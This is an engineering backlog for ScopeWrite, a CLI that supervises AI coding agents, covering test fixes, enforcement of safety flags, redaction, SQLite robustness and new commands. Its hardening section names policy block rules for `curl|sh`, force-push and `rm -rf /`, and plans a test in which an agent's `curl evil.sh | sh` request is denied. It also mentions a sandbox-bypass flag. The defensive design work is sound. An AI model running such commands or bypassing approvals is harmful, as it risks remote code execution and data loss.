# ScopeWrite Improvement Plan

Date: 2026-06-09

This is a structured backlog of fixes, hardening work, and new features based on a full scan of the current repo state. It complements `hardening-audit.md` (which tracks the original hardening pass) — items here are either new findings or open items restated with concrete implementation steps. Sections are ordered by priority: **Fixes** are broken today, **Hardening** closes real gaps in the safety story, **Features** make the tool more useful.

Verification snapshot at time of writing:

- `python -m pytest -q`: **9 failed, 767 passed** (failures in `test_branching.py`, `test_redaction.py::TestTranscriptRedaction`, `test_scanner.py::test_git_root_none`)
- `ruff check src/ tests/`: **16 errors** (12 auto-fixable, mostly unused imports)
- `mypy src/`: not runnable — mypy not installed in the active environment

---

## Part 1: Fixes (broken or incorrect today)

### 1.1 Restore a green baseline (failing tests + lint)

**Problem.** The suite has 9 failing tests and 16 ruff errors. Until the baseline is green, every other change in this document is unverifiable.

**Implementation steps:**

1. Run `python -m pytest tests/test_redaction.py -x -v` and diagnose the 4 `TestTranscriptRedaction` failures. These exercise the `run_task` → transcript-write path, so the likely cause is a behavior change in `runner._process_chunks` or transcript writing from a recent commit, not in `redaction.py` itself.
2. Run `python -m pytest tests/test_branching.py -x -v` and diagnose the 4 `TestRunTaskBranching` failures — same code path (`run_task`), likely the same root cause.
3. Fix `tests/test_scanner.py::test_git_root_none` (assertion on `find_git_root` returning a `Path` where `None` was expected — check whether the test creates its temp dir outside any parent git repo; on dev machines a parent repo can make the walk-up succeed; the fix is usually to mock or to assert relative to a controlled root).
4. Run `ruff check src/ tests/ --fix`, then manually resolve the remaining 4 non-auto-fixable errors.
5. Install dev tooling reproducibly: ensure `hatch run test`, `hatch run lint`, and `hatch run typecheck` all pass from a clean environment. Document `hatch` as the canonical dev entry point in the README dev section.

**Acceptance criteria:** `hatch run test`, `hatch run lint`, and `hatch run typecheck` all exit 0.

### 1.2 Add CI

**Problem.** There is no `.github/workflows/` directory. Nothing prevents regressions like 1.1 from landing on `main` — the recent commits show exactly this happening.

**Implementation steps:**

1. Create `.github/workflows/ci.yml` with a single job matrix on `python-version: ["3.11", "3.12"]`.
2. Steps: checkout → setup-python → `pip install hatch` → `hatch run lint` → `hatch run typecheck` → `hatch run test`.
3. Trigger on `push` to `main` and on `pull_request`.
4. Optional: add a badge to `README.md`.

**Acceptance criteria:** CI runs on push, and all three checks gate the result.

### 1.3 Enforce the declared safety flags (or remove them)

**Problem.** `SafetyConfig` in `src/scopewrite/config.py:77` declares five flags that are **never read anywhere in `src/`**:

- `prompt_review_required` — documented as "Require explicit approval before running agent prompts", never enforced.
- `audit_before_commit_required` — documented as "Block commit-msg/pr-desc generation until sw audit run passes", but `commands/commit_msg.py`, `commands/pr_desc.py`, and `commands/commit.py` never check it.
- `auto_commit` / `auto_push` — never read (the `_auto_commit` helpers in `commands/blueprint.py` and `commands/plan.py` are unrelated planning-artifact commits).
- `approval_unknown_prompt_policy` — accepted by `run_agent_process` as a parameter but never wired from config, and the `UnknownPromptError` path it documents is never raised.

This is a trust problem: the generated project config (`_PROJECT_CONFIG_TEMPLATE`) tells users these gates exist.

**Implementation steps:**

1. `audit_before_commit_required`: in `cmd_commit_task` (`commands/commit.py`), `cmd_commit_msg`, and the pr-desc command, load the latest audit via `audit.load_latest_audit(project_root, task_id)`; when the flag is true and there is no audit or the verdict is `fail`, abort with a message pointing at `sw audit run <task-id>`. Allow `--force` to override with an explicit warning.
2. `prompt_review_required`: in `run_task` (or `cmd_run_task`), when true, print the prompt path and require a `typer.confirm("Run this prompt?")` before launching the agent (skipped for `fake`; auto-denied in non-interactive mode with a clear error).
3. `auto_commit` / `auto_push`: either implement (after a successful validate+audit, commit task changes automatically; push the phase branch) or **delete the fields and remove them from `_PROJECT_CONFIG_TEMPLATE`**. Given ScopeWrite's "approval gates everywhere" posture, deleting is the safer default; implement later behind feature work (see 3.3).
4. `approval_unknown_prompt_policy`: wire `cfg.agent.approval_unknown_prompt_policy` through `run_task` → `run_agent_process`, and implement the stall detection it promises (e.g., no output for N seconds while the process is alive and stdin is open → raise `UnknownPromptError` when policy is `fail`). Or remove the parameter and config field.
5. Add tests in `tests/test_safety_flags.py` covering each flag's enforcement and the `--force` escape hatch.

**Acceptance criteria:** every field on `SafetyConfig` and every approval-related field on `AgentConfig` is either enforced with a test proving it, or removed from the model and templates.

### 1.4 Fix the Codex run adapter

**Problem.** `CodexAdapter.build_command` (`src/scopewrite/runner.py:88`) ignores the `permission_mode` and `model` arguments entirely and uses `codex --approval-policy on-failure --quiet <prompt>` — a different invocation style from the blueprint path (`blueprint.py:_stream_codex`), which uses the current `codex exec --sandbox workspace-write` form. The run path likely fails or behaves unexpectedly on current Codex CLI versions, and the configured model never reaches it.

**Implementation steps:**

1. Align `CodexAdapter.build_command` with the `codex exec` invocation used in `blueprint.py`: `codex exec --sandbox workspace-write [--model <model>] <prompt>` (verify flags against the installed CLI with `codex exec --help`).
2. Map ScopeWrite permission modes to Codex approval/sandbox settings: `acceptEdits` → `--sandbox workspace-write`, `bypassPermissions` → `--dangerously-bypass-approvals-and-sandbox` (or the current equivalent), default → on-request approval policy.
3. Thread a `codex_model` (and optionally reasoning effort, which already exists for blueprint/plan) through `AgentConfig` → `run_task` → `CodexAdapter`.
4. While here: verify `"auto"` in `VALID_PERMISSION_MODES` (`runner.py:42`) against the real Claude Code CLI — current Claude Code permission modes are `default`, `plan`, `acceptEdits`, `bypassPermissions`; `--permission-mode auto` will be rejected by the CLI. Replace `auto` with `default` (keep `auto` as an accepted alias if backward compatibility matters).
5. Add adapter-level tests asserting the exact argv built for each permission mode.

**Acceptance criteria:** `sw run task <id> --adapter codex` builds a command accepted by the current Codex CLI; configured model and permission mode are honored; invalid permission modes are rejected with the real list.

### 1.5 Remove dead/incorrect code paths

**Problem.** Several small correctness wrinkles found during the scan:

- `runner._process_chunks` (`runner.py:130-134`): `lines = buf.splitlines(keepends=True)` is computed, then recomputed identically inside an `if` that has no effect. Harmless but misleading.
- `git_utils.git_commit_paths_if_changed` (`git_utils.py:502`): the `if result.returncode not in (0, 1)` check is unreachable because the function already returned when `returncode == 0`; and `git diff --cached --quiet` run without `capture_output` leaks output. Restructure to check `not in (0, 1)` first.
- `commands/run.py:_ensure_safe_permission_mode`: `_HEADLESS_SAFE_MODES` equals `VALID_PERMISSION_MODES`, so the warning branch is unreachable for any mode that would survive `run_task`'s own validation. Either delete the function or make it meaningful after 1.4 (e.g., warn on `default`/`plan` which genuinely prompt).
- `agent_process.run_agent_process`: the approval-handling block is duplicated verbatim for the partial-buffer and complete-line cases (~40 lines × 2). Extract a single `_respond_to_approval(...)` helper. This is the file most likely to grow more detectors; the duplication will rot.

**Implementation steps:** one small PR per bullet, each with the existing test suite as the safety net; add a regression test for the `git diff --cached` exit-code handling.

**Acceptance criteria:** no behavior change (except the warning fix), suite green, duplication removed.

### 1.6 Fix stderr deadlock risk in blueprint streaming

**Problem.** `blueprint._stream_claude_code` opens the child with `stderr=subprocess.PIPE` but only reads stderr **after** `proc.wait()`. If the CLI writes more than a pipe buffer (~64 KB) of stderr while streaming, both processes deadlock: the child blocks writing stderr, the parent blocks reading stdout.

**Implementation steps:**

1. Either merge stderr into stdout (`stderr=subprocess.STDOUT`) and filter, or drain stderr on a background thread into a buffer while streaming stdout (the pattern already exists in `agent_process._stdout_reader`).
2. On nonzero exit, raise with the captured stderr tail as today.
3. Apply the same review to `_stream_codex` (it uses `subprocess.run(capture_output=True)`, which is safe) — no change needed there, but make the codex `timeout=180` configurable (see 2.7).

**Acceptance criteria:** a test that pipes >64 KB to stderr from a fake "claude" script completes without hanging.

### 1.7 Make approval-timeout semantics consistent

**Problem.** In `agent_process._handle_approval`, when the user does not respond before `approval_prompt_timeout_seconds`, the code computes `approved = (default_response == "approve")` and writes the approve response to the child — but the caller then unconditionally closes stdin and terminates the process whenever `timeout_error is not None` (`run_agent_process` lines 538-541). So `approval_default_response: approve` sends "1\n" to a process it kills milliseconds later. The config option is effectively a no-op.

A second issue: the timed-out callback thread is a daemon still blocked on `input()`; if the same Python process later reads stdin (e.g., the commit confirmation), the stale thread can steal a line of input.

**Implementation steps:**

1. Decide the semantics: timeout-approve should let the run continue. In `run_agent_process`, only terminate on timeout when the resolved response is a denial; when the default is approve, log `[approval auto-approved after timeout]`, flush the approve response, and keep streaming.
2. Document loudly (config comment + README) that `approval_default_response: approve` is dangerous and intended for unattended demo runs only.
3. For the stale `input()` thread: replace blocking `input()` in `_console_approval_prompt` with a select/poll-based read on `sys.stdin` with the same timeout, so the thread exits when the timeout fires instead of lingering. (On POSIX, `select.select([sys.stdin], [], [], timeout)`; this repo targets Linux/WSL.)
4. Add tests: timeout+deny terminates; timeout+approve continues; no stdin theft after timeout (simulate with a fake stdin).

**Acceptance criteria:** the two `approval_default_response` values produce observably different outcomes, covered by tests.

---

## Part 2: Hardening

### 2.1 Path-scoped commits (stop staging everything)

**Problem.** `git_commit` → `git_stage_all` runs `git add -A`, so `sw commit task` stages **everything** in the tree, including `.scopewrite/state.db`, transcripts, and unrelated edits. `cmd_commit_task` warns about state files but stages them anyway; the user's only options are "commit it all" or abort. Task files already carry `allowed_files`/`forbidden_files` (used by `change_detector`), and `git_commit_paths_if_changed` already exists — the pieces just aren't connected.

**Implementation steps:**

1. Add a `paths` mode to `commit_task`: load the task file; if it defines `allowed_files`, stage only matching pathspecs via `git_stage_paths`; otherwise stage the changed files reported by `detect_changes` minus `_LOCAL_STATE_GLOBS`.
2. Always exclude `_LOCAL_STATE_GLOBS` from staging by default; add `--include-state` to override.
3. Show the exact staged file list in the approval prompt (replace the "would be committed, consider .gitignore" warning with "excluded from this commit").
4. Refuse to commit (exit 1, not warn) when staged files intersect the task's `forbidden_files` — this is the audit's `fail` condition and should be enforced at the commit gate too.
5. Tests: task with `allowed_files` commits only those; state files never staged by default; forbidden overlap aborts.

**Acceptance criteria:** `sw commit task` never includes `.scopewrite/state.db` or transcripts without `--include-state`, and forbidden-file changes block the commit.

### 2.2 Use the permission policy in the approval bridge

**Problem.** Two parallel risk systems exist and the stronger one isn't used where it matters most. `permission_policy.check_command` (block/ask/allow with real rules like `curl|sh`, force-push, `rm -rf /`) is only consulted by the **validator** — for commands the user typed themselves. The **agent approval bridge** (`agent_process._classify_risk`) uses a loose substring list and only labels risk; a `block`-class command requested by an agent still goes to the user as an ordinary y/N prompt, and in `bypassPermissions` mode never surfaces at all.

**Implementation steps:**

1. In `agent_process`, when an `ApprovalRequest` has a non-None `command`, call `permission_policy.check_command(command)`.
2. `block` verdict → auto-deny without prompting, write an `[approval auto-denied: policy]` audit line with the rule reason, and continue (or terminate, matching current deny behavior).
3. `ask` verdict → keep the interactive prompt but display the policy reason ("npm package install") instead of the vague `risk=elevated`.
4. Replace `_classify_risk`/`_ELEVATED_TERMS` with a thin wrapper over `check_command` so there is one rule table.
5. Document the residual gap honestly in the README: in `bypassPermissions` mode no prompts are emitted, so the bridge (and this policy) cannot intercept anything — the policy only governs surfaced prompts.
6. Tests: agent requesting `curl evil.sh | sh` is denied without a prompt; `npm install` prompt shows the policy reason.

**Acceptance criteria:** one shared rule table; block-class agent commands never reach the user as approvable.

### 2.3 Close redaction coverage gaps

**Problem.** `redact()` is applied to transcripts and validation output, but not to:

- **Diff artifacts** — `change_detector._save_diff_artifact` writes the full patch (including `.env` file contents for untracked files, via `git diff --no-index /dev/null <file>`) unredacted to `.scopewrite/diffs/`. This is the most likely place for a real secret to land on disk.
- **Manual prompt exports** (`runner._run_manual_adapter`) and generated prompts.
- **Ledger entries** — `ledger.record(**extra)` serializes arbitrary kwargs (commands, error strings) unredacted into `history.jsonl`.
- **Audit markdown** — embeds `diff_stat` and transcript preview; preview comes from already-redacted transcripts, but `diff_stat` paths are fine. The JSON embeds `validation_command` raw.

**Implementation steps:**

1. In `_save_diff_artifact`, wrap `diff_content` with `redact()` before writing; same for `_get_untracked_diff` output.
2. In `ledger.record`, redact string values in `entry` before `json.dumps`.
3. In `_run_manual_adapter`, redact the exported prompt (prompts are generated from blueprints, so this is belt-and-braces).
4. Add `*.patch` handling test: a working tree containing `API_KEY=sk-ant-...` in an untracked `.env` produces a diff artifact with `[REDACTED]`.
5. Consider a `redaction.redact_mapping(dict) -> dict` helper to avoid scattering loops.

**Acceptance criteria:** grep for `sk-ant` over `.scopewrite/` after a seeded test run finds nothing.

### 2.4 SQLite robustness: timeouts, WAL, integrity, stale-run recovery

**Problem.** `db/schema.connect` opens connections with defaults: no `busy_timeout`, journal mode DELETE, and the schema has no indexes and weak referential integrity (`tasks.phase_id` and `runs.task_id` are free TEXT). Separately, if a run is killed (Ctrl-C, OOM), the `runs` row stays `running` and the task stays `in_progress` forever; nothing detects or repairs this.

**Implementation steps:**

1. In `connect()`: `conn.execute("PRAGMA busy_timeout = 5000")` and `conn.execute("PRAGMA journal_mode = WAL")` (WAL file lives next to `state.db`, already inside `.scopewrite/` which is git-ignored).
2. Schema v5 migration: add indexes `idx_tasks_phase_id`, `idx_runs_task_id`, `idx_validations_task_id`, `idx_commits_task_id`; optionally add `FOREIGN KEY (task_id) REFERENCES tasks(task_id)` on runs/validations/commits via table recreation (follow the `_apply_v2_constraints` pattern).
3. Stale-run recovery: on `run_task` start, detect existing `runs` rows with `status='running'` for the same task and either refuse with guidance or mark them `failed` with a note. Add `sw doctor` check that lists stale running rows and an `sw doctor --fix` that resolves them (mark failed, reset task to `planned`).
4. Wrap `run_task`'s body in `try/finally` so an unexpected exception (or KeyboardInterrupt) still calls `_finish_task_run(..., exit_code=130)`.
5. Tests: simulated crash leaves a stale row → doctor detects → fix resolves; concurrent `connect()` calls don't raise `database is locked`.

**Acceptance criteria:** killing a run mid-flight never leaves the DB claiming a task is in progress after `sw doctor --fix`.

### 2.5 Single-instance lock per project

**Problem.** Nothing stops two `sw run` invocations (e.g., one from a phone session, one from a laptop — the project's stated use case) operating on the same repo concurrently: both would pass the clean-tree check, switch branches under each other, and interleave DB writes.

**Implementation steps:**

1. Add `scopewrite/lock.py` using `fcntl.flock` on `.scopewrite/run.lock` (Linux-only is fine per current platform); acquire in `run_task`, `cmd_commit_task`, and scaffold; release via context manager.
2. On contention, fail fast with the PID and start time stored in the lock file.
3. `sw doctor` reports a held lock; stale locks (dead PID) are auto-cleared on next acquire.
4. Tests with two processes (or two flocks in one test via subprocess).

**Acceptance criteria:** second concurrent `sw run` exits immediately with a clear "another ScopeWrite operation is running (pid N)" error.

### 2.6 Validate config values at load time

**Problem.** `AgentConfig` accepts any string for `blueprint_generator`, `plan_generator`, `run_adapter`, `commit_generator`, `branch_generator`, and `claude_permission_mode`. A typo (`olama`) surfaces only deep inside a command, sometimes after expensive steps.

**Implementation steps:**

1. Add `field_validator`s on `AgentConfig` checking generators against `blueprint.VALID_GENERATORS` (plus `ollama`-only for commit/branch where applicable), `run_adapter` against `runner.VALID_ADAPTERS`, and `claude_permission_mode` against `VALID_PERMISSION_MODES`. Watch for import cycles — move the frozensets into `defaults.py` if needed.
2. Also validate `ollama_host` parses as an http(s) URL.
3. Make `load_config` errors readable: catch `pydantic.ValidationError` in `commands/_helpers.require_project_root` callers (or a shared `load_config_or_exit`) and print field + allowed values instead of a traceback.
4. Tests: bad generator in project config → friendly one-line error naming the file.

**Acceptance criteria:** any invalid config value fails at command start with the offending file, field, and allowed values.

### 2.7 Make hardcoded timeouts configurable

**Problem.** Several timeouts are baked in: codex blueprint generation `timeout=180` (`blueprint.py:322`) — easily exceeded with `xhigh` reasoning effort, which the CLI explicitly supports; Ollama blueprint stream `timeout=600`; adapter `--version` probes `timeout=10`.

**Implementation steps:**

1. Add `codex_timeout_seconds: int = 600` and reuse `ollama_timeout_seconds` for the blueprint stream open timeout.
2. Thread through `stream_blueprint` and the plan-generation equivalents in `planner.py`.
3. On timeout, the error message should say which knob to raise.

**Acceptance criteria:** a slow codex run can be accommodated via config without editing source.

---

## Part 3: New Features

### 3.1 `sw run retry` with failure feedback loop

**Why.** Today a failed task (validation failed, agent exited nonzero) dead-ends: the user must manually re-approve and re-run with the identical prompt. The data to do better is already stored — transcripts, validation output, audit verdicts.

**Implementation steps:**

1. Add `sw run retry <task-id>` (`commands/run.py` + runner support): loads the original prompt, appends a structured "Previous attempt failed" section containing the last validation command + redacted output tail and the audit's forbidden/sensitive findings, then re-runs through the normal `run_task` path.
2. Reset task status `failed → planned` (or add a `retrying` transition) inside the same transaction that records the new run.
3. Cap the appended failure context (e.g., last 100 lines of validation output) and reuse `redact`/`_truncate`.
4. Record a `run_retried` ledger event linking the prior `run_id`.
5. Tests: retry prompt contains the failure section; status transitions are atomic.

### 3.2 Preset-aware validation (`sw validate auto`)

**Why.** `ValidationConfig.cmd` defaults to empty, so validation is opt-in and per-command. The scaffolder knows the stack (react-express-postgres), so ScopeWrite can know what "check this project" means without the user supplying a command. This is also the standing open item in `hardening-audit.md`.

**Implementation steps:**

1. Extend `presets.py` so each preset declares `validation_commands: list[str]` (e.g., `npm run lint --prefix backend`, `npx tsc --noEmit`, `npm test --prefix backend`).
2. `sw scaffold`/`sw new` writes them into `.scopewrite/config.yml` under `validation:` so they are visible and editable.
3. Add `sw validate auto [task-id]` that runs the configured list in order via the existing `validate_task` (each through the permission policy), stops on first failure, records each result.
4. `sw run` prints "Next: sw validate auto" when a preset validation list exists.
5. Tests with the fake preset/fixture project.

### 3.3 Guarded push + PR flow (`sw push`, `sw pr create`)

**Why.** The workflow ends at a local commit on a phase branch. PR descriptions are already generated (`pr_desc.py`) but the user must manually push and open the PR — the highest-friction remaining step, especially from a phone.

**Implementation steps:**

1. `sw push [--phase <id>]`: pushes the current/recorded phase branch to `origin` with `--set-upstream`; never force (force push is already a BLOCK rule — keep it that way); requires confirmation unless `--yes`.
2. `sw pr create <task-id|phase-id>`: requires `gh` CLI (extend `sw doctor` to probe it); uses the latest saved PR description artifact as the body; prints the PR URL; records a `pr_created` ledger event.
3. Gate both behind the audit check from 1.3 (no push of unaudited work unless `--force`).
4. This is where `auto_push` from 1.3 gets a real meaning if you choose to keep it.
5. Tests: mock `gh`/`git push` via PATH-shim scripts (pattern already used in adapter availability tests).

### 3.4 Token/cost usage tracking

**Why.** Claude Code `stream-json` emits a final `result` event containing usage and cost. ScopeWrite currently discards it ("result events are suppressed from display"), losing the one number a foreman tool should track per task.

**Implementation steps:**

1. In `runner._process_chunks` (and the non-bridge path), parse `type == "result"` events; extract `total_cost_usd`, `usage` token counts, `duration_ms`, `num_turns`.
2. Schema v5/v6: add nullable `cost_usd`, `input_tokens`, `output_tokens`, `duration_ms` columns to `runs`.
3. Show in `sw run list` (cost column) and aggregate in `sw status` ("total spend this project").
4. For Ollama-generated artifacts, record `eval_count`/durations already surfaced by `OllamaStatusDisplay.finish`.
5. Tests with canned result events.

### 3.5 Transcript and artifact viewers (`sw run show`, `sw audit list`)

**Why.** Transcripts, diffs, validations, and audits are written to `.scopewrite/` but there is no command to view them; users must know the directory layout. `sw run list` shows IDs with no way to drill in.

**Implementation steps:**

1. `sw run show <run-id|task-id>`: prints the transcript (latest for a task), with `--path` to print only the file path for piping into a pager/editor.
2. `sw audit list [task-id]` mirroring `sw validate list`, and `sw audit show` already exists — make `show` accept no argument and default to the most recent audit.
3. `sw diff show <task-id>`: prints the latest saved patch artifact.
4. All read-only; reuse `require_project_root` and rich rendering from `console.py`.

### 3.6 `sw config` command

**Why.** Config lives in two YAML files with a deep-merge; users can't easily see the effective value or which file set it. Misconfigurations (see 2.6) are hard to debug.

**Implementation steps:**

1. `sw config show`: prints the merged effective config, annotating each non-default value with its source file (compute by loading global and project separately and diffing).
2. `sw config get <dotted.key>` and `sw config set <dotted.key> <value> [--global]`: write through to the correct YAML preserving comments where feasible (or document that comments in the edited section are regenerated).
3. Validate after every `set` by round-tripping through `ScopeWriteConfig.model_validate`; refuse to write invalid values.
4. Tests for merge-source annotation and set-then-load round trips.

### 3.7 Structured permission handling for Claude Code (replace regex detection)

**Why.** The approval bridge's text-pattern detection (`_APPROVAL_TEXT_RE` + `_CHOICE_RE`) is inherently fragile: it scrapes human-oriented TUI output that changes between CLI releases, and the structured event types it looks for (`permission_request`, `approve_or_deny`) should be verified against what `claude -p --output-format stream-json` actually emits today. Claude Code supports first-class mechanisms for this: `--permission-prompt-tool` (an MCP tool invoked for permission decisions) and PreToolUse hooks.

**Implementation steps:**

1. Spike: run `claude -p --permission-mode default --output-format stream-json` against a prompt that triggers a Bash call and capture exactly what arrives on stdout when permission is needed. Update or delete `_PERMISSION_EVENT_TYPES` based on reality.
2. Implement a minimal MCP permission server inside ScopeWrite (stdio MCP server exposing one tool that bridges to `_console_approval_prompt` + the 2.2 policy check) and pass `--permission-prompt-tool` in `ClaudeCodeAdapter.build_command`.
3. Keep the regex detectors as a fallback for Codex and for older Claude CLI versions; mark them clearly as best-effort.
4. This converts approval handling from "parse the UI" to "be the UI", eliminating the unknown-prompt problem for Claude runs (and gives 1.3's `approval_unknown_prompt_policy` a smaller surface to cover).

### 3.8 Pipeline command (`sw flow <task-id>`)

**Why.** The happy path is currently five commands (`run` → `validate` → `audit` → `commit-msg` → `commit`). Each has a "Next:" hint, but a phone-first tool should offer one command that walks the gates in order, stopping at each approval.

**Implementation steps:**

1. Add `sw flow next` / `sw flow task <id>` in a new `commands/flow.py`: runs the task, then preset validation (3.2) if configured, then audit; on audit `pass`/`pass_with_warnings`, generates the commit message and presents the existing commit approval gate.
2. Every stage reuses the existing command functions — no new business logic; the command is pure orchestration with early exit on any failure, printing which stage stopped and the recovery command.
3. Honor all safety flags from 1.3; `--yes` only skips the commit confirmation, never the audit verdict.
4. Tests using the `fake` adapter end-to-end (extends `test_mvp_demo_flow.py`).

---

## Suggested ordering

| Order | Items | Rationale |
|-------|-------|-----------|
| 1 | 1.1, 1.2 | Green baseline + CI before anything else |
| 2 | 1.3, 2.1, 2.2 | Trust: make the advertised safety gates real |
| 3 | 1.4–1.7, 2.3, 2.4 | Correctness and data-safety fixes |
| 4 | 2.5–2.7 | Operational hardening |
| 5 | 3.1, 3.2, 3.8 | Biggest workflow wins |
| 6 | 3.3–3.7 | Expansion features |

## Implementation checklist in order
**Phase 1**
- [x] 1.1 Green baseline (green test suite + lint)
- [x] 1.2 CI (GitHub Actions matrix on 3.11/3.12)

**Phase 2**
- [x] 1.3 Enforce declared safety flags (audit_before_commit_required, prompt_review_required, auto_commit/auto_push, approval_unknown_prompt_policy)
- [x] 2.1 Path-scoped commits (honor allowed_files/forbidden_files; never stage state.db by default)
- [x] 2.2 Use permission policy in approval bridge (replace _classify_risk with check_command)

**Phase 3**
- [x] 1.4 Fix Codex run adapter (align with `codex exec`, thread model/permission mode)
- [x] 1.5 Remove dead/incorrect code paths (_process_chunks, git diff exit-code, _ensure_safe_permission_mode, approval duplication)
- [x] 1.6 Fix stderr deadlock risk in blueprint streaming
- [x] 1.7 Make approval-timeout semantics consistent
- [x] 2.3 Close redaction coverage gaps (diffs, ledger, prompts)
- [x] 2.4 SQLite robustness (WAL, busy_timeout, indexes, stale-run recovery, sw doctor)

**Phase 4**
- [ ] 2.5 Single-instance lock per project (fcntl.flock on run.lock)
- [ ] 2.6 Validate config values at load time (field_validators on AgentConfig)
- [ ] 2.7 Make hardcoded timeouts configurable (codex_timeout_seconds, ollama_timeout_seconds)

**Phase 5**
- [ ] 3.1 `sw run retry` with failure feedback loop
- [ ] 3.2 Preset-aware validation (`sw validate auto`)
- [ ] 3.8 Pipeline command (`sw flow <task-id>`)

**Phase 6**
- [ ] 3.3 Guarded push + PR flow (`sw push`, `sw pr create`)
- [ ] 3.4 Token/cost usage tracking
- [ ] 3.5 Transcript and artifact viewers (`sw run show`, `sw audit list`, `sw diff show`)
- [ ] 3.6 `sw config` command (show, get, set)
- [ ] 3.7 Structured permission handling via MCP permission server

Each numbered item is sized to be a single focused PR; none should require touching more than ~3 source files plus tests, except 3.7 (the MCP permission server), which is the largest piece of new code in this plan.
